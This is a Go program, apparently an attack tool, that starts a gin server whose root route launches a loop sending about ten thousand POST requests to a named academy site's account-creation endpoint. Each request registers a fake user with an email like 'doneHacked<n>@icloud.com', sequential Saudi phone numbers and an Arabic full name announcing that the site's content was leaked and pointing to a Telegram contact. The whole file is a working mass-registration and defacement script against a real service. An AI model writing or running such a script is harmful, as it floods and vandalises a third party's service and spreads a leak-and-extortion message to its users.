package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
)

const (
	endpointURL   = "https://auth.acadimiat.com/account/new-user"
	totalRequests = 20000
)

type NewUserPayload struct {
	AcademyID       string `json:"academyId"`
	ConfirmPassword string `json:"confirmPassword"`
	Email           string `json:"email"`
	Fullname        string `json:"fullname"`
	Password        string `json:"password"`
	Phone           string `json:"phone"`
}

type RequestResult struct {
	ID     int
	Status int
	Body   string
	Err    error
}

func sendRequest(client *http.Client, id int, payload []byte) RequestResult {
	req, err := http.NewRequest(http.MethodPost, endpointURL, bytes.NewReader(payload))
	if err != nil {
		return RequestResult{ID: id, Err: err}
	}

	req.Header.Set("Accept", "application/json")
	req.Header.Set("Content-Type", "application/json")

	resp, err := client.Do(req)
	if err != nil {
		return RequestResult{ID: id, Err: err}
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return RequestResult{
			ID:     id,
			Status: resp.StatusCode,
			Err:    err,
		}
	}

	return RequestResult{
		ID:     id,
		Status: resp.StatusCode,
		Body:   strings.TrimSpace(string(body)),
	}
}

func logResult(logger *slog.Logger, result RequestResult) {
	if result.Err != nil {
		logger.Error(
			"request failed",
			"request", result.ID,
			"status", result.Status,
			"reason", result.Err.Error(),
		)
		return
	}

	reason := result.Body
	if reason == "" {
		reason = http.StatusText(result.Status)
	}

	if result.Status >= 200 && result.Status < 300 {
		logger.Info(
			"request succeeded",
			"request", result.ID,
			"status", result.Status,
			"reason", reason,
		)
		return
	}

	logger.Error(
		"request failed",
		"request", result.ID,
		"status", result.Status,
		"reason", reason,
	)
}

func run() {
	log := slog.New(slog.NewTextHandler(os.Stdout, nil))

	client := &http.Client{
		Timeout: 20 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	for i := 10000; i <= totalRequests; i++ {
		body, err := payload(i)
		if err != nil {
			log.Error("failed to marshal request payload", "request", i, "reason", err.Error())
			continue
		}

		result := sendRequest(client, i, body)
		logResult(log, result)
	}
}

func payload(increment int) ([]byte, error) {
	return json.Marshal(NewUserPayload{AcademyID: "rihlat-alnajah-mae-eabdallah-alturkii",
		ConfirmPassword: "9m]2&f.Sj'%Gtih",
		Email:           fmt.Sprintf("doneHacked%d@icloud.com", increment),
		Fullname:        "تم كشف وتسريب المحتوى بالكامل للتواصل تلجرام @CobraaSupport ",
		Password:        "9m]2&f.Sj'%Gtih",
		Phone:           "+966" + strconv.Itoa(554670000+increment)})
}

func startA(ctx *gin.Context) {
	go run()
	ctx.JSON(200, gin.H{
		"mesaage": "s",
	})
}

func main() {
	app := gin.Default()
	app.GET("/", startA)
	app.Run(":8080")
}
